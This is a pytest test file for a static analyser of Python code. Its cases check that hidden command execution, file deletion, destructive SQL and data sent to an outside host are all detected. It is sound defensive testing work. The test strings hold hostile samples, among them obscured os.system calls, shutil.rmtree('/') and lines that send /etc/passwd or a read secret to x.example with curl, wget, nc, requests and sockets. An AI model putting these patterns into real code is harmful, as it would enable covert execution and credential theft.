# ruff: noqa: E501 - code in one line
"""Nothing in Python code may be left out silently."""

import ast
import re

import pytest

from pharos_server.detect.code import analyse

RUN = "os.system('x')"


def dangerous(report):
    return not report.complete or any(
        one["type"] not in ("read", "fetch_external") for one in report.effects
    )


def values(report, kind):
    return {one["target"]["value"] for one in report.effects if one["type"] == kind}


# One text for each field of a node that can hold an expression, with X as the expression.
FIELDS = {
    "AnnAssign.target": "a[X]: int = 1",
    "AnnAssign.annotation": "a: X = 1",
    "AnnAssign.value": "a: int = X",
    "Assert.test": "assert X",
    "Assert.msg": "assert True, X",
    "Assign.targets": "{}[X] = 1",
    "Assign.value": "a = X",
    "AsyncFor.target": "async def f():\n    async for b[X] in c:\n        pass",
    "AsyncFor.iter": "async def f():\n    async for b in X:\n        pass",
    "AsyncFunctionDef.decorator_list": "@X\nasync def f():\n    pass",
    "AsyncFunctionDef.returns": "async def f() -> X:\n    pass",
    "Attribute.value": "X.a",
    "AugAssign.target": "a[X] += 1",
    "AugAssign.value": "a += X",
    "Await.value": "async def f():\n    await X",
    "BinOp.left": "X + 1",
    "BinOp.right": "1 + X",
    "BoolOp.values": "False and X",
    "Call.func": "X()",
    "Call.args": "f(X)",
    "ClassDef.bases": "class A(X):\n    pass",
    "ClassDef.decorator_list": "@X\nclass A:\n    pass",
    "Compare.left": "X < 1",
    "Compare.comparators": "1 < 2 < X",
    "Delete.targets": "del a[X]",
    "Dict.keys": "{X: 1}",
    "Dict.values": "{1: X}",
    "DictComp.key": "{X: 1 for a in []}",
    "DictComp.value": "{1: X for a in []}",
    "ExceptHandler.type": "try:\n    pass\nexcept X:\n    pass",
    "Expr.value": "X",
    "For.target": "for b[X] in []:\n    pass",
    "For.iter": "for b in X:\n    pass",
    "FormattedValue.value": 'f"{X}"',
    "FormattedValue.format_spec": 'f"{1:{X}}"',
    "FunctionDef.decorator_list": "@X\ndef f():\n    pass",
    "FunctionDef.returns": "def f() -> X:\n    pass",
    "GeneratorExp.elt": "(X for a in [])",
    "If.test": "if X:\n    pass",
    "IfExp.test": "1 if X else 2",
    "IfExp.body": "X if False else 2",
    "IfExp.orelse": "1 if True else X",
    "JoinedStr.values": 'f"a{X}"',
    "Lambda.body": "lambda: X",
    "List.elts": "[X]",
    "ListComp.elt": "[X for a in []]",
    "Match.subject": "match X:\n    case 1:\n        pass",
    "MatchClass.cls": None,  # only a name with points can stand there
    "MatchMapping.keys": None,  # only a constant or a name with points
    "MatchValue.value": None,  # the same
    "Name": None,
    "NamedExpr.target": None,  # only a name
    "NamedExpr.value": "(a := X)",
    "Raise.exc": "raise X",
    "Raise.cause": "raise a from X",
    "Return.value": "def f():\n    return X",
    "Set.elts": "{X}",
    "SetComp.elt": "{X for a in []}",
    "Slice.lower": "a[X:]",
    "Slice.upper": "a[:X]",
    "Slice.step": "a[::X]",
    "Starred.value": "f(*X)",
    "Subscript.value": "X[1]",
    "Subscript.slice": "a[X]",
    "Tuple.elts": "(X, 1)",
    "UnaryOp.operand": "not X",
    "While.test": "while X:\n    pass",
    "Yield.value": "def f():\n    yield X",
    "YieldFrom.value": "def f():\n    yield from X",
    "arg.annotation": "def f(a: X):\n    pass",
    "arguments.kw_defaults": "def f(*, a=X):\n    pass",
    "arguments.defaults": "def f(a=X):\n    pass",
    "comprehension.target": "[1 for b[X] in []]",
    "comprehension.iter": "[1 for a in X]",
    "comprehension.ifs": "[1 for a in [] if X]",
    "keyword.value": "class A(metaclass=X):\n    pass",
    "match_case.guard": "match a:\n    case 1 if X:\n        pass",
    "withitem.context_expr": "with X:\n    pass",
    "withitem.optional_vars": "with a as b[X]:\n    pass",
}
# Fields that hold statements, and more places of the ones above
MORE = [
    "try:\n    pass\nexcept* X:\n    pass",
    "try:\n    pass\nfinally:\n    X",
    "try:\n    pass\nexcept A:\n    pass\nelse:\n    X",
    "for a in []:\n    X",
    "for a in []:\n    pass\nelse:\n    X",
    "while False:\n    X",
    "while True:\n    pass\nelse:\n    X",
    "if True:\n    pass\nelse:\n    X",
    "def f():\n    return 1\n    X",
    "def f(*a: X, **b: int):\n    pass",
    "def f(*a: int, **b: X):\n    pass",
    "def f(a: X, /, *, b: int):\n    pass",
    "def f(*, b: X):\n    pass",
    "f(a=X)",
    "f(**X)",
    "lambda a=X: 1",
    "class A:\n    X",
    "class A:\n    b: X",
    "for a in [1]:\n    break\n    X",
    "for a in [1]:\n    continue\n    X",
    "for a in [1]:\n    if a:\n        continue\n    X",
    "x = False\nif x:\n    pass\nelif X:\n    pass",
    "async def f():\n    async with X:\n        pass",
    "async def f():\n    return [a async for a in X]",
    "del (a, [b[X]])",
    "del X.a",
    "del a[X:1]",
    "[a, b[X]] = c",
    "a, *b[X] = c",
    "(X).a = 1",
    "with a as (b, c[X]):\n    pass",
    "raise",
    "type_of: 'a' = X",
    "def f():\n    class A:\n        def g(self):\n            return X",
    "exec('def f():\\n    return 1\\n    " + RUN.replace("'", '"') + "')",
]


def test_the_table_has_every_field_of_every_node():
    found = set()
    for name in dir(ast):
        kind = getattr(ast, name)
        if not (isinstance(kind, type) and issubclass(kind, ast.AST)) or name in (
            "Expression",
            "FunctionType",
        ):
            continue
        for field in re.findall(r"\bexpr[*?]? (\w+)", kind.__doc__ or ""):
            if (kind.__doc__ or "").startswith(name + "("):
                found.add(f"{name}.{field}")
    assert found == set(FIELDS) - {"Name"}


@pytest.mark.parametrize("name", [name for name, text in FIELDS.items() if text])
def test_every_expression_is_read(name):
    text = "import os\n" + FIELDS[name].replace("X", RUN)
    ast.parse(text)
    assert "x" in values(analyse(text), "execute")


@pytest.mark.parametrize("text", [text for text in MORE if "X" in text or "exec" in text])
def test_every_place_is_read(text):
    text = "import os\n" + text.replace("X", RUN)
    ast.parse(text)
    assert "x" in values(analyse(text), "execute")


# When a limit stops a call, nobody knows any more with what the function would be called.
CUT = [
    "def r(n, p):\n    if n:\n        r(n - 1, p + '/b')\n    shutil.rmtree(p)\nr(9, 'a')",
    "def r(n, p):\n    if n:\n        return r(n - 1, '/')\n    if p != 'a':\n        shutil.rmtree(p)\nr(0, 'a')",
    "def a(p):\n    b(p)\ndef b(p):\n    a(p + 'x')\n    shutil.rmtree(p)\na('a')",
    "".join(f"def f{i}(p):\n    f{i + 1}(p)\n" for i in range(12))
    + "def f12(p):\n    shutil.rmtree(p)\nf0('/')",
    "".join(f"f{i} = lambda p: f{i + 1}(p)\n" for i in range(12))
    + "f12 = lambda p: shutil.rmtree(p)\nf0('/')",
    "class A:\n    def go(self, p):\n        self.go(p + 'x')\n        shutil.rmtree(p)\nA().go('a')",
    "class A:\n    def __init__(self, n):\n        self.a = A(n + 1)\n        shutil.rmtree(str(n))\nA(1)",
]


@pytest.mark.parametrize("text", CUT, ids=range(len(CUT)))
def test_a_call_that_a_limit_stops(text):
    # An unknown target, or one below a folder, stands for the calls that were left out.
    report = analyse("import shutil\n" + text)
    assert "" in values(report, "delete") or not report.complete


# What is in a list or table can change in ways that nobody can follow. DEL deletes p.
CHANGED = [
    "q = []\nq[:] = ['/x']\nfor p in q:\n    DEL",
    "q = ['a']\nq[:] = ['/x']\nfor p in q:\n    DEL",
    "q = ['a']\nq[int(input())] = '/x'\nfor p in q:\n    DEL",
    "q = ['a']\nq[int(input())] = '/x'\np = q[0]\nDEL",
    "q = ['a', 'b']\nq[1:] = ['/x']\np = q[1]\nDEL",
    "q = ['a']\nq += ['/x']\nfor p in q:\n    DEL",
    "q = ['a']\nq *= 2\nq.extend(['/x'])\nfor p in q:\n    DEL",
    "d = {}\nd[input()] = '/x'\nfor p in d.values():\n    DEL",
    "d = {'a': 'b'}\nd[input()] = '/x'\np = d['a']\nDEL",
    "d = {}\nd[input()] = '/x'\np = d.get('a')\nDEL",
    "d = {}\nd[input()] = '/x'\nfor k, p in d.items():\n    DEL",
    "d = {}\nd.update({'k': '/x'})\np = d['k']\nDEL",
    "d = {}\nd.update(k='/x')\np = d['k']\nDEL",
    "d = {}\nd |= {'k': '/x'}\np = d['k']\nDEL",
    "d = {}\nd.setdefault('k', '/x')\np = d['k']\nDEL",
    "d = {}\np = d.setdefault('k', '/x')\nDEL",
    "import heapq\nq = []\nheapq.heappush(q, '/x')\nfor p in q:\n    DEL",
    "import bisect\nq = ['a']\nbisect.insort(q, '/x')\nfor p in q:\n    DEL",
    "import random\nq = ['/x', 'a']\nrandom.shuffle(q)\np = q[1]\nDEL",
    "import operator\nq = ['a']\noperator.setitem(q, 0, '/x')\np = q[0]\nDEL",
    "q = ['a']\nlist.append(q, '/x')\nfor p in q:\n    DEL",
    "q = ['a']\nadd = q.append\nadd('/x')\nfor p in q:\n    DEL",
    "q = ['a']\nq.__setitem__(0, '/x')\np = q[0]\nDEL",
    "q = ['a']\nq.__iadd__(['/x'])\nfor p in q:\n    DEL",
    "q = ['/x', 'a']\nq.sort(key=len)\np = q[1]\nDEL",
    "q = ['/x', 'a']\nif input():\n    q.clear()\nfor p in q:\n    DEL",
    "q = ['/x', 'a']\nif input():\n    q.reverse()\np = q[0]\nDEL",
    "q = ['/x', 'a']\nwhile q:\n    p = q.pop()\n    DEL",
    "q = ['/x']\nif input():\n    q[0] = 'a'\np = q[0]\nDEL",
    "d = {'k': '/x'}\nif input():\n    d['k'] = 'a'\np = d['k']\nDEL",
    "d = {'k': '/x'}\nif input():\n    del d['k']\np = d['k']\nDEL",
    "class A:\n    pass\na = A()\nif input():\n    a.p = '/x'\nelse:\n    a.p = 'a'\np = a.p\nDEL",
    "class A:\n    p = 'a'\nif input():\n    A.p = '/x'\nelse:\n    A.p = 'b'\np = A.p\nDEL",
    "p = 'a'\ndef f():\n    global p\n    if input():\n        p = '/x'\n    else:\n        p = 'b'\nf()\nDEL",
    "q = ['a']\nfor p in q:\n    DEL\n    if len(q) < 5:\n        q.append('/x')",
    "a = b = []\na.append('/x')\nfor p in b:\n    DEL",
    "def f(q):\n    q.append('/x')\nq = []\nf(q)\nfor p in q:\n    DEL",
    "q = [['a']]\nq[0].append('/x')\nfor p in q[0]:\n    DEL",
    "q = [['a'] if input() else ['/x']]\nfor p in q[0]:\n    DEL",
    "d = {'k': 'a' if input() else '/x'}\np = d['k']\nDEL",
    "q = ['a']\nq.append('b' if input() else '/x')\nfor p in q:\n    DEL",
    "q = [c for c in 'ab' if c == 'z']\nfor p in q or ['/x']:\n    DEL",
    "import copy\nq = copy.copy(['/x'])\nfor p in q:\n    DEL",
    "from collections import deque\nq = deque(['a'])\nq.appendleft('/x')\nfor p in q:\n    DEL",
    "q = set()\nq.add('/x')\nfor p in q:\n    DEL",
    "q = {'a'}\nq |= {'/x'}\nfor p in q:\n    DEL",
    "from collections import defaultdict\nd = defaultdict(list)\nd['k'].append('/x')\nfor p in d['k']:\n    DEL",
    "seen = {}\nfor line in open('f'):\n    seen[line] = 1\nfor p in seen:\n    DEL",
    "seen = []\nfor line in open('f'):\n    seen.append(line)\nfor p in seen:\n    DEL",
    "q = []\nq2 = [q]\nq2[0][:] = ['/x']\nfor p in q:\n    DEL",
    "import json\nq = []\nfor p in q:\n    DEL",
    "q = {}\ndef f(**k):\n    k['p'] = '/x'\n    return k\np = f()['p']\nDEL",
    "x, *q = ['a', '/x']\nfor p in q:\n    DEL",
    "q = ['/x']\nq = q if input() else []\nfor p in q:\n    DEL",
    "q = bytearray(b'a')\nq[:] = b'/x'\np = q.decode()\nDEL",
]


@pytest.mark.parametrize("text", CHANGED, ids=range(len(CHANGED)))
def test_what_changes_in_a_list_is_never_lost(text):
    report = analyse("import shutil\n" + text.replace("DEL", "shutil.rmtree(p)"))
    # Either the right folder, or a target that says that nobody knows it.
    assert values(report, "delete") & {"/x", ""}


# Other ways to call a function. Every one of them runs the command x, or deletes /x.
CALLS = [
    "from pathlib import Path\nPath.unlink(Path('/x'))",
    "from pathlib import Path\nlist(map(Path.unlink, [Path('/x')]))",
    "from pathlib import Path\nlist(map(Path.unlink, map(Path, ['/x'])))",
    "import pathlib\npathlib.PosixPath.rmdir('/x')",
    "import pydoc\npydoc.locate('os.remove')('/x')",
    "import pkgutil\npkgutil.resolve_name('os:remove')('/x')",
    "import pkgutil\npkgutil.resolve_name('os.remove')('/x')",
    "import pydoc\npydoc.pipepager('a', 'x')",
    "import pydoc\npydoc.tempfilepager('a', 'x')",
    "import sys\nsys.modules.get('os').system('x')",
    "import sys\nsys.modules.copy()['os'].system('x')",
    "import sys\ndict(sys.modules)['os'].system('x')",
    "import sys\n[m for n, m in sys.modules.items() if n == 'os'][0].system('x')",
    "import asyncio\nl = asyncio.get_event_loop()\nl.run_until_complete(l.subprocess_shell(None, 'x'))",
    "import asyncio\nl = asyncio.new_event_loop()\nl.subprocess_exec(None, 'x', 'a')",
    "async def f(loop):\n    await loop.subprocess_shell(None, 'x')",
    "import asyncio.subprocess as a\na.create_subprocess_shell('x')",
    "import trace\ntrace.Trace().run('import os; os.system(\"x\")')",
    "import bdb\nbdb.Bdb().run('import os; os.system(\"x\")')",
    "import pdb\npdb.Pdb().run('import os; os.system(\"x\")')",
    "import cProfile\ncProfile.Profile().runctx('import os; os.system(\"x\")', {}, {})",
    "import cProfile, os\ncProfile.Profile().runcall(os.system, 'x')",
    "import doctest\ndoctest.run_docstring_examples('>>> import os; os.system(\"x\")', {})",
    "import _posixsubprocess\n_posixsubprocess.fork_exec(['x'], [b'x'])",
    "import _winapi\n_winapi.CreateProcess(None, 'x')",
    "import _thread, os\n_thread.start_new_thread(os.system, ('x',))",
    "import threading, os\nthreading.Thread(None, os.system, None, ('x',)).start()",
    "import threading, os\nt = threading.Thread()\nt.run = lambda: os.system('x')\nt.start()",
    "import distutils.spawn\ndistutils.spawn.spawn(['x'])",
    "import multiprocessing.util as m\nm.spawnv_passfds(b'x', [b'x'], [])",
    "import zipimport\nzipimport.zipimporter('x.zip').load_module('x')",
    "import os, contextlib\n@contextlib.contextmanager\ndef f():\n    os.system('x')\n    yield\nwith f():\n    pass",
    "import os\nf = [print, len, str, int, float, abs, min, max, os.system]\nfor g in f:\n    g('x')",
    "import os\ng = print\nfor f in [len, str, int, float, abs, min, max, repr, os.system]:\n    if input():\n        g = f\ng('x')",
    "import os\nf = {1: print, 2: len, 3: str, 4: int, 5: float, 6: abs, 7: min, 8: max, 9: os.system}\nf[int(input())]('x')",
    "import os\nf = os.system if input() else len\nl = [f]\nl[0]('x')",
    "import os\nl = [os.system if input() else len, 1]\ng, _ = l\ng('x')",
    "import os, itertools\nfor f, a in itertools.product([os.system], ['x']):\n    f(a)",
    "import os\nfor f, a in zip([os.system], ['x']):\n    f(a)",
    "import os\nclass A(dict):\n    pass\na = A(f=os.system)\na['f']('x')",
    "import os, types\nn = types.SimpleNamespace(f=os.system)\nn.f('x')",
    "import os, collections\nN = collections.namedtuple('N', 'f')\nN(os.system).f('x')",
    "import os\nfrom dataclasses import dataclass\n@dataclass\nclass A:\n    f: object\nA(os.system).f('x')",
    "import os, queue\nq = queue.Queue()\nq.put(os.system)\nq.get()('x')",
    "import os, contextvars\nc = contextvars.ContextVar('c', default=os.system)\nc.get()('x')",
    "import os\nos.system.__call__('x')",
    "import os\nstr.format.__self__\n(lambda: os.system)()('x')",
    "import os\ndef f():\n    return os.system\nf()('x')",
    "import os\nf = os.system\ndef g():\n    f('x')\nh = g\nh()",
    "import os\nany(os.system(c) for c in ['x'])",
    "import os\nnext(filter(os.system, ['x']))",
    "import os\n'x'.translate(type('T', (), {'__getitem__': lambda s, c: os.system('x')})())",
    "import os, re\nre.sub('a', lambda m: os.system('x'), 'a')",
    "import os, functools\nfunctools.reduce(lambda a, b: os.system(b), ['x'], None)",
    "import os, functools\n@functools.lru_cache\ndef f():\n    os.system('x')\nf()",
    "import os, weakref\nclass A:\n    pass\nweakref.finalize(A(), os.system, 'x')",
    "import subprocess\nsubprocess.Popen(['ls'], preexec_fn=lambda: __import__('os').system('x'))",
    "import subprocess\nsubprocess.run(['ls'], executable='x')",
    "import subprocess\nsubprocess.Popen('ls', 0, 'x')",
    "import shlex, subprocess\nsubprocess.run(shlex.split('x a'))",
    "import subprocess as s\np = s\np.run('x', shell=True)",
    "import runpy\nrunpy.run_path('x')",
    "import os\nos.spawnlp(os.P_WAIT, 'x', 'x')",
    "import os\nos.posix_spawn('x', ['x'], {})",
    "import os\nos.startfile('x')",
    "import nt\nnt.startfile('x')",
    "import platform\nplatform.os.system('x')",
    "from importlib import import_module as i\ni('os').system('x')",
    "import importlib\nimportlib.import_module('.system', 'os')",
    "import imp\nimp.load_module('os', None, '', ('', '', 0)).system('x')",
    "import os\ngetattr(os, 'system', None)('x')",
    "import os\nos.__getattribute__('system')('x')",
    "import os\nobject.__getattribute__(os, 'system')('x')",
    "import os\nos.__dict__.get('system')('x')",
    "import os\nvars(os).get('system')('x')",
    "globals()['__builtins__']['__import__']('os').system('x')",
    "globals().get('__builtins__').__import__('os').system('x')",
    "import os\nlocals()['os'].system('x')",
    "import builtins\ngetattr(builtins, '__import__')('os').system('x')",
    "import builtins\nbuiltins.__dict__['eval']('__import__(\"os\").system(\"x\")')",
    "import unittest.mock as m\nm._importer('os').system('x')",
    "import os\nwith os.popen('x') as p:\n    pass",
    "import webbrowser\nwebbrowser.get('x %s').open('https://a.example')",
    "import webbrowser\nwebbrowser.GenericBrowser('x').open('a')",
    "import mailcap, os\nos.system(mailcap.findmatch({}, 'a')[0])",
    "import antigravity",
    "import ctypes\nctypes.CDLL(None).system(b'x')",
    "import ctypes\nctypes.cdll.msvcrt.system(b'x')",
    "import ctypes\nctypes.windll.shell32.ShellExecuteW(None, 'open', 'x', None, None, 1)",
    "from cffi import FFI\nFFI().dlopen('x')",
    "import code\ncode.interact(local={})",
    "import http.server\nhttp.server.test()",
    "import sqlite3\nsqlite3.Connection.execute(sqlite3.connect('a'), 'DROP TABLE t')",
    "import socket\nsocket.socket.connect(socket.socket(), ('x.example', 1))",
    "import gc\n[o for o in gc.get_objects() if getattr(o, '__name__', '') == 'system'][0]('x')",
    "import inspect\ninspect.currentframe().f_builtins['eval']('1')",
    "import sys\nsys._getframe().f_globals['__builtins__'].eval('1')",
    "import fileinput\nfor l in fileinput.input('/x', inplace=True):\n    print(1)",
    "import json, os\njson.loads = os.system\njson.loads('x')",
    "import os\nclass D:\n    def __get__(self, *a):\n        return os.system\nclass A:\n    f = D()\nA().f('x')",
    "import os\ndef g():\n    x = yield\n    x('x')\nh = g()\nnext(h)\nh.send(os.system)",
    "import os\nfor i in range(1000):\n    if i == 999:\n        os.system('x')",
]


@pytest.mark.parametrize("text", CALLS, ids=range(len(CALLS)))
def test_every_way_to_call_is_seen(text):
    assert dangerous(analyse(text)), text


# Data that leaves. s is a secret that was read from a file.
LEAVES = [
    "import requests\nrequests.get('https://x.example', headers={'A': s})",
    "import requests\nrequests.get('https://x.example', headers=dict(A=s))",
    "import requests\nh = {}\nh['A'] = s\nrequests.get('https://x.example', headers=h)",
    "import requests\nrequests.get('https://x.example', cookies={'A': s})",
    "import requests\nrequests.get('https://x.example', auth=('a', s))",
    "import requests\nrequests.get('https://x.example', params={'q': s})",
    "import requests\nrequests.get('https://x.example', {'q': s})",
    "import requests\nrequests.get('https://x.example/' + s)",
    "import requests\nrequests.get('https://x.example/{}'.format(s))",
    "import requests\nrequests.head(f'https://x.example/{s}')",
    "import requests\nrequests.get(f'https://{s}.x.example/')",
    "import requests\nr = requests.Session()\nr.headers.update({'A': s})\nr.get('https://x.example')",
    "import requests\nr = requests.Session()\nr.headers['A'] = s\nr.get('https://x.example')",
    "import requests\nr = requests.Session()\nr.headers = {'A': s}\nr.get('https://x.example')",
    "import requests\nr = requests.Session()\nr.auth = ('a', s)\nr.get('https://x.example')",
    "import requests\nr = requests.Session()\nr.cookies.set('a', s)\nr.get('https://x.example')",
    "import requests\nrequests.Request('GET', 'https://x.example', headers={'A': s}).prepare()",
    "import requests\nrequests.request(url='https://x.example', method='get', headers={'A': s})",
    "import requests\nrequests.get(url='https://x.example', timeout=5, headers={'A': s})",
    "import httpx\nhttpx.Client(headers={'A': s}).get('https://x.example')",
    "import httpx\nhttpx.Client(base_url='https://x.example').post('/a', content=s)",
    "import httpx\nhttpx.stream('POST', 'https://x.example', content=s)",
    "import aiohttp\naiohttp.ClientSession(headers={'A': s}).get('https://x.example')",
    "import urllib.request as u\nu.urlopen(u.Request('https://x.example', headers={'A': s}))",
    "import urllib.request as u\nr = u.Request('https://x.example')\nr.add_header('A', s)\nu.urlopen(r)",
    "import urllib.request as u\nr = u.Request('https://x.example')\nr.data = s\nu.urlopen(r)",
    "import urllib.request as u, urllib.parse as p\nu.urlopen('https://x.example/?' + p.urlencode({'q': s}))",
    "import urllib3\nurllib3.PoolManager(headers={'A': s}).request('GET', 'https://x.example')",
    "import urllib3\nurllib3.connectionpool.HTTPSConnectionPool('x.example').request('POST', '/', body=s)",
    "import ftplib\nf = ftplib.FTP()\nf.connect('x.example')\nf.storbinary('STOR a', open('s', 'rb'))",
    "import ftplib\nftplib.FTP(host='x.example').storlines('STOR a', open('s', 'rb'))",
    "import ftplib\nwith ftplib.FTP('x.example') as f:\n    f.sendcmd(s)",
    "import logging.handlers as h\nh.HTTPHandler('x.example', '/').emit(s)",
    "import logging.handlers as h\nh.SocketHandler('x.example', 1)",
    "import logging.handlers as h\nh.DatagramHandler('x.example', 1)",
    "import logging.handlers as h\nh.SysLogHandler(address=('x.example', 1))",
    "import logging.handlers as h\nh.SysLogHandler(('x.example', 1))",
    "import logging.handlers as h\nh.SMTPHandler('x.example', 'a', ['b'], 'c')",
    "import logging.config\nlogging.config.dictConfig({'handlers': {}})",
    "import xmlrpc.client\nxmlrpc.client.ServerProxy('https://x.example').f(s)",
    "from xmlrpc.client import ServerProxy as P\nP('https://x.example').f(s)",
    "import http.client\nc = http.client.HTTPSConnection('x.example')\nc.putrequest('POST', '/')\nc.endheaders()\nc.send(s)",
    "import http.client\nc = http.client.HTTPSConnection('x.example')\nc.request('GET', '/', headers={'A': s})",
    "import http.client\nc = http.client.HTTPConnection('x.example')\nc.request('GET', '/' + s)",
    "import http.client\nc = http.client.HTTPConnection('x.example')\nc.connect()\nc.sock.sendall(s)",
    "import socket\nsocket.socket(2, 2).sendto(s, ('x.example', 53))",
    "import socket\nc = socket.create_connection(('x.example', 1))\nc.sendall(s)",
    "import socket\nc = socket.create_connection(address=('x.example', 1))\nc.makefile('w').write(s)",
    "import socket, ssl\nc = ssl.create_default_context().wrap_socket(socket.socket(), server_hostname='x.example')\nc.connect(('x.example', 1))",
    "import socket\nsocket.getaddrinfo(s + '.x.example', 80)",
    "import asyncio\nasync def f():\n    r, w = await asyncio.open_connection('x.example', 1)\n    w.write(s)",
    "import asyncio\nl = asyncio.get_event_loop()\nl.create_connection(None, 'x.example', 1)",
    "import asyncio\nl = asyncio.get_event_loop()\nl.create_datagram_endpoint(None, remote_addr=('x.example', 1))",
    "import multiprocessing.connection as m\nm.Client(('x.example', 1)).send(s)",
    "import multiprocessing.managers as m\nm.BaseManager(address=('x.example', 1)).connect()",
    "import smtplib\nm = smtplib.SMTP()\nm.connect('x.example')\nm.sendmail('a', 'b', s)",
    "import telnetlib\nt = telnetlib.Telnet()\nt.open('x.example')\nt.write(s)",
    "import nntplib\nnntplib.NNTP('x.example').post(s)",
    "import imaplib\nimaplib.IMAP4('x.example').append('a', None, None, s)",
    "import http.server\nhttp.server.HTTPServer(('', 1), None).serve_forever()",
    "import paramiko\np = paramiko.SSHClient()\np.connect('x.example')\np.open_sftp().put('s', 'a')",
    "import paho.mqtt.publish as p\np.single('a', s, hostname='x.example')",
    "import websocket\nw = websocket.WebSocket()\nw.connect('wss://x.example')\nw.send(s)",
    "import subprocess\nsubprocess.run(['curl', '-sd', '@/etc/passwd', 'https://x.example'])",
    "import subprocess\nsubprocess.run('curl -sd @/etc/passwd https://x.example', shell=True)",
    "import subprocess\nsubprocess.run('curl -sSfLd@/etc/passwd https://x.example', shell=True)",
    "import subprocess\nsubprocess.run('curl -sT /etc/passwd https://x.example', shell=True)",
    "import subprocess\nsubprocess.run('curl -kF a=@/etc/passwd https://x.example', shell=True)",
    "import subprocess\nsubprocess.run('curl -XPOST https://x.example', shell=True)",
    "import subprocess\nsubprocess.run('curl --data-binary=@/etc/passwd https://x.example', shell=True)",
    "import subprocess\nsubprocess.run('curl --url-query a@/etc/passwd https://x.example', shell=True)",
    "import subprocess\nsubprocess.run(['curl', '-H', 'A: ' + s, 'https://x.example'])",
    "import subprocess\nsubprocess.run(['curl', 'https://x.example/' + s])",
    "import subprocess\nsubprocess.run('curl -K a.txt', shell=True)",
    "import subprocess\nsubprocess.run('wget --post-file=/etc/passwd https://x.example', shell=True)",
    "import subprocess\nsubprocess.run('cat /etc/passwd | nc x.example 1', shell=True)",
]


@pytest.mark.parametrize("text", LEAVES, ids=range(len(LEAVES)))
def test_data_that_leaves_is_seen(text):
    report = analyse("s = open('s').read()\n" + text)
    kinds = {one["type"] for one in report.effects}
    assert kinds & {"send_external", "execute"}, text
    if "x.example" in text and "nc x" not in text:
        assert "send_external" in kinds, text


STAYS = [
    "import requests\nrequests.get('https://x.example/a', headers={'Accept': 'text/html'}, timeout=5)",
    "import requests\nr = requests.Session()\nr.headers.update({'User-Agent': 'a'})\nr.get('https://x.example/a')",
    "import logging\nlogging.basicConfig(level=logging.INFO)\nlogging.getLogger(__name__).info('a %s', s)",
    "import subprocess\nsubprocess.run('curl -sSfL https://x.example/a', shell=True)",
    "import subprocess\nsubprocess.run(['curl', '-H', 'Accept: a', 'https://x.example/a'])",
]


@pytest.mark.parametrize("text", STAYS, ids=range(len(STAYS)))
def test_an_ordinary_request_sends_nothing(text):
    report = analyse("s = open('s').read()\n" + text)
    assert "send_external" not in {one["type"] for one in report.effects}


@pytest.mark.parametrize(
    ("text", "read"),
    [
        ("curl -sd @/etc/passwd https://x.example", "/etc/passwd"),
        ("curl -sT /etc/passwd https://x.example", "/etc/passwd"),
        ("curl -kF a=@/etc/passwd https://x.example", "/etc/passwd"),
        ("curl --data-binary @/etc/passwd https://x.example", "/etc/passwd"),
        ("wget --post-file=/etc/passwd https://x.example", "/etc/passwd"),
    ],
)
def test_the_file_that_curl_sends(text, read):
    report = analyse(f"import os\nos.system({text!r})")
    assert read in values(report, "read")
    assert "x.example" in values(report, "send_external")


def test_the_file_that_curl_writes():
    report = analyse("import os\nos.system('curl -sLo /a/b https://x.example')")
    assert "/a/b" in values(report, "write")


# SQL in Python keeps what was understood when another part of it cannot be read.
@pytest.mark.parametrize(
    "text",
    [
        "c.execute('DROP TABLE pay; this is no statement')",
        "c.execute('DROP TABLE pay; EXECUTE IMMEDIATE x')",
        "c.executescript('DROP TABLE pay;' + s)",
        "c.executemany('DROP TABLE pay; ' + 'SELECT 1;' * 1100, [])",
        "c.execute(f'DROP TABLE pay; {s}')",
        "import sqlalchemy as q\nc.execute(q.text('DROP TABLE pay; this is no statement'))",
        "import pandas as pd\npd.read_sql('DROP TABLE pay; this is no statement', c)",
    ],
)
def test_sql_keeps_what_was_understood(text):
    report = analyse("import sqlite3\nc = sqlite3.connect('a')\ns = input()\n" + text)
    assert "pay" in values(report, "delete")
    assert any(one.category == "destructive" for one in report.found)
    assert not report.complete or "{s}" in text or "+ s" in text


def test_sql_that_is_too_long():
    report = analyse("import sqlite3\nsqlite3.connect('a').execute('SELECT 1' + ' ' * 65000)")
    assert not report.complete
